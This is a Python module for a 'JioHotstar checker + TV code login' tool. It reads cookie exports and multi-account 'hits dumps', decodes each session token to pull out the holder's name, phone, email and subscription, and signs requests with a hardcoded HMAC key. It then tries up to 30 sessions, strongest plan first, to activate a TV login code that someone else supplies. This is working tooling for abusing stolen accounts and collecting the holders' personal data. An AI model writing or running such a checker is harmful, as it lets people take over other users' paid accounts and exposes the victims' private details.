"""JioHotstar checker + TV code login (requests-only).

Session cookie: ``sessionUserUP`` (also ``userUP``), a JWT whose
``sub`` claim is a JSON string carrying the full capture: name,
phone, countryCode, customerType, type, isEmailVerified,
isPhoneVerified, profile, maturityLevel and subscriptions
{<country>: {<PlanKey>: {status, expiry, showAds, cnt}}}.

Live verification: Hotstar's API (api.hotstar.com aadhar + the
www.hotstar.com BFF) is Akamai/geo gated — from a non-Indian IP it
answers 403 Access Denied / the US sunset page, so a live refresh
is ATTEMPTED (bff/v2/start with the session cookies) and reported
honestly as geo-blocked when it cannot run. The capture itself
comes from the signed JWT, exactly like other Hotstar checkers.

TV login: the TV shows a QR / activation code; the code is entered
while logged in at hotstar.com/in/activate. try_hotstar_tv_login
submits the code with the loaded session to the known aadhar
activation endpoints and only claims success on a 200 success body.
From a geo-blocked IP this returns a clear geo_blocked verdict —
an Indian IP / the user's own browser is then required. QR codes
themselves cannot be scanned by the bot; the numeric/alnum code
shown next to the QR is what the user sends.

Cookie/token VALUES are never printed or logged.
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
import os
import time
import urllib.parse
from datetime import datetime, timezone

import proxyconf
import uiformat

MAX_ACCOUNTS_PER_CODE = 30
TIMEOUT = 12

PLAN_NAMES = {
    "hotstarmobile": "Mobile", "hotstar_mobile": "Mobile",
    "hotstarsuper": "Super", "hotstar_super": "Super",
    "hotstarpremium": "Premium", "hotstar_premium": "Premium",
    "hotstarvip": "VIP", "hotstar_vip": "VIP",
    "hotstaroptimum": "Optimum", "hotstar_optimum": "Optimum",
    "hotstar_special": "Special", "hotstar_bundle": "Bundle",
    "hotstarbundle": "Bundle", "disney_plus_hotstar": "Disney+ Hotstar",
    "disneyplus_hotstar": "Disney+ Hotstar",
    "disney_plus_hotstar_premium": "Disney+ Hotstar Premium",
    "jiocinema_premium": "JioCinema Premium", "jiocinema": "JioCinema",
    "jiohotstar": "JioHotstar Premium",
    "jiohotstar_premium": "JioHotstar Premium",
    "jhsmobilelite": "JHSMobileLite", "jiofiber": "JioFiber",
    "mobile": "Mobile", "super": "Super", "premium": "Premium",
    "jhs_super": "Super", "jhs_premium": "Premium", "jhs_mobile": "Mobile",
    "hotstar_premium_4k": "Premium 4K", "jiohotstar_super": "Super",
    "jiohotstar_mobile": "Mobile", "jiocinema_super": "JioCinema Super",
}
# Plan tier rank (higher = better) + the quality JioHotstar sells
# each tier at. Quality here is BY PLAN; the entitlement quality
# decoded from the session (video_quality) wins when present.
PLAN_TIERS = [
    ("premium 4k", 60, "Premium", "4K UHD"),
    ("premium", 50, "Premium", "4K UHD"),
    ("vip", 45, "VIP", "1080p FHD"),
    ("super", 40, "Super", "1080p FHD"),
    ("optimum", 35, "Optimum", "1080p FHD"),
    ("bundle", 30, "Bundle", "1080p FHD"),
    ("mobilelite", 15, "Mobile Lite", "720p HD"),
    ("mobile", 20, "Mobile", "720p HD"),
    ("jiofiber", 25, "JioFiber", "1080p FHD"),
    ("jiocinema", 20, "JioCinema", "1080p FHD"),
]
STATUS_LABELS = {"S": "Subscribed", "A": "Active", "E": "Expired",
                 "C": "Cancelled", "P": "Paused", "T": "Trial"}
QUALITY_LABELS = {"4k": "4K UHD", "uhd": "4K UHD", "fhd": "1080p FHD",
                  "hd": "720p HD", "sd": "480p SD"}
PLATFORM_WORDS = ("android", "ios", "web", "mweb", "androidtv",
                  "firetv", "appletv", "tvos", "tizen", "tizentv",
                  "webos", "roku", "chromecast", "jio", "jiostb",
                  "jio-lyf", "kepler", "pctv", "xbox", "playstation",
                  "jiophonelite", "featuremobile")


def classify_plan(plan_name, plan_key=None):
    """(tier_label, rank, quality_by_plan) for a plan name/key."""
    hay = ("%s %s" % (plan_name or "", plan_key or "")).lower()
    for needle, rank, label, quality in PLAN_TIERS:
        if needle in hay:
            return label, rank, quality
    if plan_name:
        return plan_name, 10, None
    return None, 0, None


# Session-token cookie names seen in the wild (uploaded checker script).
TOKEN_COOKIE_NAMES = (
    "sessionUserUP", "userUPDated", "userUP", "hs_id_token",
    "ADB3WEBROH", "ADB3WEBBOH", "ADB3WEBGOH", "ADB3WEBTOH",
    "hotstarauth", "authToken", "jc_auth_token", "hs_app_token",
)
SETTINGS_URL = "https://www.hotstar.com/api/internal/bff/v2/slugs/in/settings"
USER_URL = "https://api.hotstar.com/um/v7/user"
_CODE_RE = re.compile(r"(?<![A-Za-z0-9])([A-Za-z0-9]{4,8})(?![A-Za-z0-9])")


def extract_hotstar_code(text):
    if not text:
        return None
    # Full activate link: hotstar.com/in/activate?code=AB12CD
    m = re.search(r"[?&](?:code|logincode|activationCode)=([A-Za-z0-9\-]{4,10})",
                  str(text), re.I)
    if m:
        return re.sub(r"\-", "", m.group(1)).upper()
    compact = re.sub(r"[\s\-]+", "", str(text)).upper()
    if 4 <= len(compact) <= 8 and compact.isalnum():
        return compact
    cands = _CODE_RE.findall(str(text).upper())
    for c in cands:
        if any(ch.isdigit() for ch in c):
            return c
    return cands[0] if cands else None


# ---------------------------------------------------------------- cookies
def parse_hotstar_cookies_bytes(data):
    if isinstance(data, (bytes, bytearray)):
        text = bytes(data).decode("utf-8", errors="replace")
    else:
        text = data or ""
    cookies = {}
    # Netscape TSV
    for line in text.splitlines():
        parts = line.split("\t")
        if len(parts) >= 7 and parts[5].strip():
            cookies[parts[5].strip()] = urllib.parse.unquote(parts[6].strip())
    # JSON export
    if not cookies.get("sessionUserUP"):
        try:
            obj = json.loads(text)
            items = obj if isinstance(obj, list) else obj.get("cookies", [])
            for it in items if isinstance(items, list) else []:
                if isinstance(it, dict) and it.get("name"):
                    cookies[it["name"]] = urllib.parse.unquote(str(it.get("value", "")))
        except Exception:
            pass
    # raw name=value anywhere
    for name in TOKEN_COOKIE_NAMES + ("deviceId", "userCountryCode",
                                      "userHID", "userPID"):
        if not cookies.get(name):
            m = re.search(r"%s\s*=\s*\"?([A-Za-z0-9_\-\.%%\|]+)" % name, text)
            if m:
                cookies[name] = urllib.parse.unquote(m.group(1))
    # fallback: any JWT-shaped value in the file
    if not any(cookies.get(n) for n in TOKEN_COOKIE_NAMES):
        for m in re.finditer(r"[A-Za-z0-9_\-]{20,}\.[A-Za-z0-9_\-]{20,}\.[A-Za-z0-9_\-]{3,}", text):
            cookies["sessionUserUP"] = m.group(0)
            break
    return cookies


def parse_hotstar_accounts_bytes(data):
    """Every distinct session in one file (hits dumps carry many).

    Finds each distinct session JWT in the text and returns one
    cookie dict per session, sharing the file's other cookies.
    Single-session files return a one-item list (or empty).
    """
    if isinstance(data, (bytes, bytearray)):
        text = bytes(data).decode("utf-8", errors="replace")
    else:
        text = data or ""
    base = parse_hotstar_cookies_bytes(data)
    tokens, seen = [], set()
    for m in re.finditer(
            r"[A-Za-z0-9_\-]{20,}\.[A-Za-z0-9_\-]{20,}\.[A-Za-z0-9_\-]{3,}",
            text):
        tok = m.group(0)
        if tok not in seen and _decode_jwt(tok).get("sub"):
            seen.add(tok)
            tokens.append(tok)
    if not tokens:
        return [base] if session_token(base) else []
    out = []
    for tok in tokens:
        cookies = dict(base)
        cookies["sessionUserUP"] = tok
        cookies["userUP"] = tok
        out.append(cookies)
    return out


def dedupe_accounts(accounts):
    """Drop duplicate sessions (same token) keeping first occurrence."""
    out, seen = [], set()
    for acc in accounts or []:
        tok = session_token(acc.get("cookies") or {})
        key = hashlib.sha256(tok.encode()).hexdigest() if tok else None
        if key and key in seen:
            continue
        if key:
            seen.add(key)
        out.append(acc)
    return out


def session_token(cookies):
    cookies = cookies or {}
    for name in TOKEN_COOKIE_NAMES:
        if cookies.get(name):
            return cookies[name]
    return ""


def validate_cookies(cookies):
    if not session_token(cookies):
        return False, "Missing required cookie: sessionUserUP"
    return True, "ok"


def _decode_jwt(token):
    try:
        payload = token.split(".")[1]
        payload += "=" * (-len(payload) % 4)
        return json.loads(base64.urlsafe_b64decode(payload))
    except Exception:
        return {}


def _fmt_ts(ts):
    try:
        return datetime.fromtimestamp(int(ts), timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
    except Exception:
        return None


def _parse_expiry(value):
    if not value:
        return None
    try:
        return datetime.fromisoformat(str(value).replace("Z", "+00:00"))
    except Exception:
        return None


def _entitlement(sub):
    """Decode the protobuf-ish `ent` blob: platforms, quality, HDR,
    audio and the entitlement SKU/plan it carries."""
    out = {"platforms": [], "video_quality": None, "hdr": None,
           "audio": [], "entitlement_sku": None,
           "entitlement_plan": None}
    try:
        raw = base64.b64decode(sub.get("ent") or "")
    except Exception:
        return out
    words = [w.decode("utf-8", "replace")
             for w in re.findall(rb"[ -~]{2,60}", raw)]
    for word in words:
        low = word.strip(' "*').lower()
        if low in PLATFORM_WORDS and low not in out["platforms"]:
            out["platforms"].append(low)
        if low in QUALITY_LABELS:
            # Highest quality in the entitlement wins (stray "sd"
            # fragments must not mask the real fhd/4k).
            rank = {"sd": 1, "hd": 2, "fhd": 3, "uhd": 4, "4k": 4}[low]
            if rank > out.get("_quality_rank", 0):
                out["_quality_rank"] = rank
                out["video_quality"] = QUALITY_LABELS[low]
        if low in ("sdr", "hdr", "hdr10", "dolbyvision", "dolby vision"):
            out["hdr"] = low.upper().replace("DOLBYVISION", "Dolby Vision")
        if low in ("stereo", "dolby5.1", "dolbyatmos", "atmos"):
            label = {"stereo": "Stereo", "dolby5.1": "Dolby 5.1",
                     "dolbyatmos": "Dolby Atmos",
                     "atmos": "Dolby Atmos"}[low]
            if label not in out["audio"]:
                out["audio"].append(label)
        if re.search(r"\.(Monthly|Yearly|Annual|Quarterly)$", word.strip()):
            out["entitlement_sku"] = word.strip()
        if word.strip().lower() in PLAN_NAMES and not out["entitlement_plan"]:
            out["entitlement_plan"] = PLAN_NAMES[word.strip().lower()]
    return out


def hotstar_capture(cookies):
    cookies = cookies or {}
    token = session_token(cookies)
    payload = _decode_jwt(token)
    sub = {}
    try:
        sub = json.loads(payload.get("sub") or "{}")
    except Exception:
        sub = {}
    subs = sub.get("subscriptions") or {}
    now = datetime.now(timezone.utc)
    # Best subscription wins: active first, then latest expiry,
    # then highest tier — never simply the last one in the dict.
    candidates = []
    all_subs = []
    for cc, plans in subs.items():
        if not isinstance(plans, dict):
            continue
        for key, info in plans.items():
            if not isinstance(info, dict):
                continue
            plan = PLAN_NAMES.get(key.lower(), key)
            exp_dt = _parse_expiry(info.get("expiry"))
            _tier, rank, _q = classify_plan(plan, key)
            candidates.append({
                "country": cc, "key": key, "plan": plan, "info": info,
                "exp_dt": exp_dt, "rank": rank,
                "active": bool(exp_dt and exp_dt > now)})
            all_subs.append(
                "%s %s (%s, exp %s, ads %s, screens %s)" % (
                    str(cc).upper(), plan,
                    STATUS_LABELS.get(str(info.get("status")),
                                      info.get("status") or "?"),
                    str(info.get("expiry") or "")[:10] or "?",
                    "yes" if str(info.get("showAds")) == "1" else "no",
                    info.get("cnt") or "?"))
    candidates.sort(key=lambda c: (c["active"], c["exp_dt"] or now,
                                   c["rank"]), reverse=True)
    best = candidates[0] if candidates else {}
    info = best.get("info") or {}
    plan, plan_key = best.get("plan"), best.get("key")
    expiry, status = info.get("expiry"), info.get("status")
    show_ads, screens = info.get("showAds"), info.get("cnt")
    sub_country = best.get("country")
    exp_dt = best.get("exp_dt")
    plan_active = bool(best.get("active"))
    days_left = (exp_dt - now).days if exp_dt else None
    tier, rank, quality_by_plan = classify_plan(plan, plan_key)
    ent = _entitlement(sub)
    if not plan_active:
        urgency = "Expired" if plan else None
    elif days_left is not None and days_left <= 0:
        urgency = "Expires today"
    elif days_left is not None and days_left <= 7:
        urgency = "Expires within a week"
    elif days_left is not None and days_left <= 30:
        urgency = "Expires within a month"
    else:
        urgency = "Active"
    issued_ms = sub.get("issuedAt")
    session_issued = None
    if issued_ms:
        try:
            session_issued = _fmt_ts(int(issued_ms) // 1000)
        except Exception:
            pass
    return {
        "plan": plan,
        "plan_key": plan_key,
        "plan_tier": tier,
        "plan_rank": rank,
        "plan_active": plan_active,
        "is_premium_plan": bool(plan_active and rank >= 20),
        "quality_by_plan": quality_by_plan,
        "video_quality": ent["video_quality"] or quality_by_plan,
        "hdr": ent["hdr"],
        "audio": ", ".join(ent["audio"]) or None,
        "entitlement_sku": ent["entitlement_sku"],
        "entitlement_plan": ent["entitlement_plan"],
        "name": sub.get("name"),
        "phone": sub.get("phone"),
        "email": sub.get("email"),
        "country": (sub.get("countryCode") or cookies.get("userCountryCode") or sub_country or "").upper() or None,
        "expiry": str(expiry)[:10] if expiry else None,
        "expiry_full": expiry,
        "expiry_urgency": urgency,
        "subscription_status": status,
        "subscription_status_label": STATUS_LABELS.get(str(status), status),
        "status": ("ACTIVE" if plan_active else
                   "EXPIRED" if plan else "FREE / NO PLAN"),
        "show_ads": ("Yes" if str(show_ads) == "1" else
                     "No" if str(show_ads) == "0" else None),
        "screens": screens,
        "profile": sub.get("profile"),
        "maturity": sub.get("maturityLevel"),
        "customer_type": sub.get("customerType"),
        "account_type": sub.get("type"),
        "email_verified": sub.get("isEmailVerified"),
        "phone_verified": sub.get("isPhoneVerified"),
        "token_issued": _fmt_ts(payload.get("iat")),
        "token_expires": _fmt_ts(payload.get("exp")),
        "token_expired": bool(payload.get("exp") and payload["exp"] < time.time()),
        "token_version": payload.get("version") or sub.get("version"),
        "token_issuer": payload.get("iss"),
        "session_issued": session_issued,
        "device_id_present": bool(cookies.get("deviceId") or sub.get("deviceId")),
        "cookie_names": ", ".join(sorted(cookies.keys())) or None,
        "days_left": days_left,
        "all_subscriptions": "; ".join(all_subs) or None,
        "subscriptions_count": len(all_subs),
        "platforms": ", ".join(ent["platforms"]) or None,
        "platforms_count": len(ent["platforms"]),
        "account_id": (str(sub.get("hId"))[-4:].rjust(8,"*")
                       if sub.get("hId") else None),
        "login_ip_present": bool(sub.get("ip")),
        "pii_migrated": sub.get("isPiiUserMigrated"),
        "live_check": None,
    }


def _hotstarauth():
    st = int(time.time())
    auth = "st=%d~exp=%d~acl=/*" % (st, st + 12000)
    sig = hmac.new(bytes.fromhex("05fc1a01cac94bc412fc53120775f9ee"),
                   auth.encode(), hashlib.sha256).hexdigest()
    return auth + "~hmac=" + sig


_GEO_CACHE = {"at": 0.0, "result": None}
GEO_CACHE_TTL = 600


def hotstar_geo_check(force=False):
    """Anonymous JioHotstar geo reachability (NO session cookies).

    Tries HOTSTAR_GEO_PROXY/HOTSTAR_PROXY first (Render relay with
    proven Indian upstream egress, 2026-12-10: IN/Pune, settings
    endpoint HTTP 200), then the free Indian proxy pool
    (india_proxy_pool.json, untrusted). Geo-check ONLY: session
    cookies and QR activation never use these routes. Cached 10 min
    so bulk captures do not re-probe per account.
    """
    now = time.time()
    if (not force and _GEO_CACHE["result"] is not None
            and now - _GEO_CACHE["at"] < GEO_CACHE_TTL):
        return dict(_GEO_CACHE["result"])
    result = {"geo_reachable": False, "via": None, "status": None,
              "warning": "free proxies untrusted - geo check only, "
                         "never session/QR"}
    gp = (os.environ.get("HOTSTAR_GEO_PROXY", "")
          or os.environ.get("HOTSTAR_PROXY", "")).strip()
    if gp:
        try:
            import requests as _requests
            s = _requests.Session()
            s.proxies.update({"http": gp, "https": gp})
            s.trust_env = False
            # Anonymous: no cookies are set on this session, ever.
            r = s.get(SETTINGS_URL, timeout=TIMEOUT,
                      headers={"User-Agent": "Mozilla/5.0",
                               "x-country-code": "in",
                               "x-hs-platform": "web"})
            result.update(status=r.status_code, via="geo-proxy",
                          geo_reachable=bool(r.status_code == 200
                                             and len(r.text or "") > 50))
            if result["geo_reachable"]:
                _GEO_CACHE.update(at=now, result=dict(result))
                return result
        except Exception as exc:
            result.update(via="geo-proxy", error=type(exc).__name__)
    try:
        import india_proxy_pool as ipp
        pool_path = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                 "india_proxy_pool.json")
        with open(pool_path) as fh:
            proxies = (json.load(fh) or {}).get("proxies") or []
        for e in proxies[:5]:
            probe = ipp.hotstar_geo_probe(
                (e["host"], int(e["port"]), e.get("source", ""),
                 e.get("scheme") or "http"))
            result.update(status=probe["status"], via="india-pool")
            if probe["geo_reachable"]:
                result["geo_reachable"] = True
                break
    except Exception:
        pass
    _GEO_CACHE.update(at=now, result=dict(result))
    return result


def _session(cookies):
    # Indian egress for SESSION traffic only when explicitly trusted
    # (private Surfshark India etc.): HOTSTAR_PROXY_TRUSTED=1.
    # Free Indian proxies / Render free-upstream relay are geo-check
    # only - session cookies never go through them.
    hp = os.environ.get("HOTSTAR_PROXY", "").strip()
    if hp and os.environ.get("HOTSTAR_PROXY_TRUSTED", "") == "1":
        # No direct fallback: falling back to the sandbox egress would
        # silently geo-block and mask a dead Indian-egress proxy.
        import requests as _requests
        s = _requests.Session()
        s.proxies.update({"http": hp, "https": hp})
        s.trust_env = False
    else:
        s = proxyconf.make_session({})
    s.cookies.update(cookies or {})
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36",
        "x-country-code": "in", "x-hs-platform": "web",
        "x-hs-usertoken": session_token(cookies),
        "x-hs-app": "260306000",
        "x-hs-device-id": (cookies or {}).get("deviceId", ""),
        "hotstarauth": _hotstarauth(),
        "Origin": "https://www.hotstar.com",
        "Referer": "https://www.hotstar.com/in/activate",
    })
    return s


def check_hotstar_session(cookies, http_fn=None):
    """Decode capture + attempt a live refresh (geo permitting)."""
    ok, why = validate_cookies(cookies)
    cap = hotstar_capture(cookies)
    if not ok:
        return {"alive": False, "detail": why, "capture": cap}
    if not cap.get("name") and not cap.get("plan") and not cap.get("phone"):
        return {"alive": False, "detail": "sessionUserUP JWT not decodable / empty",
                "capture": cap}
    live = "not attempted"
    try:
        s = _session(cookies)
        # Settings BFF + user endpoint (from uploaded checker script);
        # merge any live email/plan and detect logged-out sessions.
        got_live = False
        for url in (SETTINGS_URL, USER_URL,
                    "https://www.hotstar.com/api/internal/bff/v2/start"):
            r = s.get(url, timeout=TIMEOUT)
            if r.status_code == 200 and "err_um_user_logged_out" in (r.text or ""):
                cap["live_check"] = "session logged out (live)"
                return {"alive": False, "detail": "session expired (live)",
                        "capture": cap}
            if r.status_code == 200 and len(r.text or "") > 50:
                got_live = True
                try:
                    body = r.json()
                    body = body.get("body") or body.get("data") or body
                    if isinstance(body, str):
                        body = json.loads(body)
                    if isinstance(body, dict):
                        cap["email"] = cap.get("email") or body.get("email") \
                            or body.get("emailId") or body.get("userEmail")
                        raw_plan = str(body.get("planName") or
                                       body.get("currentPlan") or
                                       body.get("activePlanName") or
                                       body.get("subscriptionType") or
                                       body.get("tier") or
                                       body.get("plan") or "").strip()
                        if raw_plan and raw_plan.lower() not in (
                                "free", "basic", "guest", "none", "null"):
                            cap["plan"] = cap.get("plan") or PLAN_NAMES.get(
                                raw_plan.lower().replace(" ", "_"), raw_plan)
                except Exception:
                    pass
                new = s.cookies.get("sessionUserUP")
                if new and new != cookies.get("sessionUserUP"):
                    merged = hotstar_capture({**cookies, "sessionUserUP": new})
                    merged["email"] = merged.get("email") or cap.get("email")
                    cap = merged
                break
            if r.status_code in (403, 404):
                live = ("geo-blocked from this IP (HTTP %d) — capture from "
                        "signed session JWT" % r.status_code)
                continue
            live = "live refresh HTTP %d" % r.status_code
        if got_live:
            live = "live refresh OK (HTTP 200)"
    except Exception as exc:
        live = "live refresh unreachable (%s) — capture from signed session JWT" % type(exc).__name__
    if not live.startswith("live refresh OK"):
        # Anonymous geo probe (no session cookies): if the Indian
        # egress route reaches JioHotstar, say so instead of a bare
        # geo-blocked — the session itself is still never sent
        # through the untrusted geo proxy.
        try:
            geo = hotstar_geo_check()
        except Exception:
            geo = {}
        if geo.get("geo_reachable"):
            live = ("geo endpoint reachable via Indian egress "
                    "(HTTP %s, anonymous check) — session not sent "
                    "through untrusted proxy; capture from signed "
                    "session JWT" % geo.get("status"))
    cap["live_check"] = live
    return {"alive": True, "detail": live, "capture": cap}


# ---------------------------------------------------------------- TV code
_ACTIVATE_URLS = [
    ("POST", "https://api.hotstar.com/in/aadhar/v2/web/in/user/activate"),
    ("POST", "https://api.hotstar.com/in/aadhar/v2/firetv/in/users/logincode/activate"),
    ("PUT", "https://api.hotstar.com/in/aadhar/v2/firetv/in/users/logincode/"),
    ("POST", "https://www.hotstar.com/api/internal/bff/v2/activate"),
]


def try_one_account(code, cookies):
    s = _session(cookies)
    last = ""
    for method, url in _ACTIVATE_URLS:
        try:
            r = s.request(method, url, timeout=TIMEOUT,
                          json={"code": code, "logincode": code,
                                "activationCode": code})
        except Exception as exc:
            last = "network %s" % type(exc).__name__
            continue
        body = (r.text or "")[:300]
        if r.status_code == 200 and not re.search(
                r"error|invalid|fail", body, re.I):
            return {"ok": True, "verdict": "success", "detail": "code accepted"}
        if r.status_code in (403, 404) and ("Access Denied" in body or not body):
            last = ("geo-blocked (HTTP %d) — JioHotstar activation needs "
                    "an Indian IP" % r.status_code)
            continue
        last = "HTTP %d %s" % (r.status_code, body[:120])
        if r.status_code in (400, 401, 422):
            return {"ok": False, "verdict": "invalid_code", "detail": last}
    verdict = "geo_blocked" if "geo-blocked" in last else "failed"
    return {"ok": False, "verdict": verdict, "detail": last}


def try_hotstar_tv_login(code, accounts, progress_cb=None, attempt_fn=None,
                         max_accounts=MAX_ACCOUNTS_PER_CODE):
    accounts = list(accounts or [])
    # Try the strongest accounts first: active plan, highest tier,
    # most days left. Known-expired ones go last (still tried if
    # nothing active is loaded — the JWT may be stale).
    def _strength(acc):
        cap = acc.get("capture") or {}
        return (bool(cap.get("plan_active")), cap.get("plan_rank") or 0,
                cap.get("days_left") if cap.get("days_left") is not None else -9999)
    accounts.sort(key=_strength, reverse=True)
    accounts = accounts[:max_accounts]
    if not accounts:
        return {"ok": False, "verdict": "no_accounts", "account": None,
                "tried": 0, "total": 0, "last_detail": "no valid accounts loaded"}
    attempt = attempt_fn or (lambda c, acc: try_one_account(c, acc.get("cookies") or {}))
    last = ""
    for i, acc in enumerate(accounts, 1):
        cap = acc.get("capture") or {}
        if progress_cb:
            label = cap.get("name") or cap.get("phone") or "account %d" % i
            if cap.get("plan"):
                label += " — %s" % cap["plan"]
                if cap.get("days_left") is not None:
                    label += " (%dd left)" % cap["days_left"]
            progress_cb(i, len(accounts), label)
        res = attempt(code, acc)
        if res.get("ok"):
            return {"ok": True, "verdict": "success", "account": cap,
                    "tried": i, "total": len(accounts), "last_detail": ""}
        last = res.get("detail") or ""
        if res.get("verdict") in ("invalid_code", "geo_blocked"):
            return {"ok": False, "verdict": res["verdict"], "account": None,
                    "tried": i, "total": len(accounts), "last_detail": last}
    return {"ok": False, "verdict": "failed", "account": None,
            "tried": len(accounts), "total": len(accounts), "last_detail": last}


def format_hotstar_progress(tried, total, label):
    return ("<b>%s JioHotstar TV Login</b>\n%s\n%s Trying account %d/%d\n👤 %s"
            % (uiformat.pe("hotstar", "📺"), uiformat.progress_bar(tried, total),
               uiformat.spinner(tried), tried, total, uiformat.safe(label)))


CAPTURE_ROWS = [
    ("Plan", "plan"), ("Plan tier", "plan_tier"),
    ("Plan key", "plan_key"), ("Status", "status"),
    ("Subscription", "subscription_status_label"),
    ("Expiry", "expiry"), ("Days left", "days_left"),
    ("Auto-renew", "auto_renew"), ("On Hold", "on_hold"),
    ("Trial", "trial"),
    ("Expiry note", "expiry_urgency"),
    ("Video quality", "video_quality"), ("HDR", "hdr"),
    ("Audio", "audio"), ("Ads", "show_ads"),
    ("Screens", "screens"), ("Name", "name"),
    ("Phone", "phone"), ("Email", "email"),
    ("Country", "country"), ("Profile", "profile"),
    ("Maturity", "maturity"), ("Account type", "account_type"),
    ("Customer type", "customer_type"),
    ("Email verified", "email_verified"),
    ("Phone verified", "phone_verified"),
    ("Entitlement SKU", "entitlement_sku"),
    ("Entitlement plan", "entitlement_plan"),
    ("All subscriptions", "all_subscriptions"),
    ("Platforms", "platforms"),
    ("Account ID", "account_id"),
    ("Session issued", "session_issued"),
    ("Token issued", "token_issued"),
    ("Token expires", "token_expires"),
    ("Token expired", "token_expired"),
    ("Live check", "live_check"),
]


def _row_value(cap, key):
    value = (cap or {}).get(key)
    if value is None or value == "":
        return None
    return value


def capture_lines(cap):
    cap = cap or {}
    return "\n".join("  • %s: %s" % (label, uiformat.safe(_row_value(cap, key)))
                     for label, key in CAPTURE_ROWS
                     if _row_value(cap, key) is not None)


def plain_capture(cap):
    """Plain-text full capture (results files / ZIP)."""
    cap = cap or {}
    return "\n".join("%s: %s" % (label, _row_value(cap, key))
                     for label, key in CAPTURE_ROWS
                     if _row_value(cap, key) is not None)


def format_hotstar_card(cap, footer=None):
    """Rich capture card: plan / account / session tables."""
    cap = cap or {}
    def rows(keys):
        return [(label, _row_value(cap, key))
                for label, key in CAPTURE_ROWS if key in keys
                and _row_value(cap, key) is not None]
    sections = [
        {"header": "Plan", "slot": "crown", "fallback": "👑",
         "rows": rows({"plan", "plan_tier", "status", "subscription_status_label",
                       "expiry", "days_left", "expiry_urgency",
                       "video_quality", "hdr", "audio", "show_ads",
                       "screens", "entitlement_sku", "entitlement_plan"})},
        {"header": "Account", "slot": "user", "fallback": "👤",
         "rows": rows({"name", "phone", "email", "country", "profile",
                       "maturity", "account_type", "email_verified",
                       "phone_verified", "account_id"})},
        {"header": "Session", "slot": "key", "fallback": "🔑",
         "rows": rows({"all_subscriptions", "platforms", "session_issued",
                       "token_expires", "token_expired", "live_check"})},
    ]
    title = "JioHotstar capture"
    if cap.get("status"):
        title += " — %s" % cap["status"]
    return uiformat.capture_card(title, sections, footer=footer,
                                 title_slot="hotstar",
                                 title_fallback="📺")


def format_hotstar_success(account, tried):
    return format_hotstar_card(
        account,
        footer="✅ TV logged in! (tried %d account(s))" % tried)


def format_hotstar_failure(verdict, tried, total, detail):
    msgs = {
        "no_accounts": "No JioHotstar account loaded — send the cookie file first.",
        "invalid_code": "Code invalid or expired — get a fresh code from the TV (codes live only a few minutes).",
        "geo_blocked": ("JioHotstar activation is geo-blocked from this "
                        "server IP (needs Indian IP). Enter the code at "
                        "hotstar.com/in/activate in your own browser while "
                        "logged in, or scan the TV QR with the JioHotstar app."),
    }
    return uiformat.capture_card(
        "JioHotstar TV login failed (%d/%d)" % (tried, total),
        [{"header": "What happened", "slot": "error", "fallback": "❌",
          "bullets": [msgs.get(verdict, "The code was not accepted.")] +
                     ([detail] if detail else [])}],
        title_slot="hotstar", title_fallback="📺")
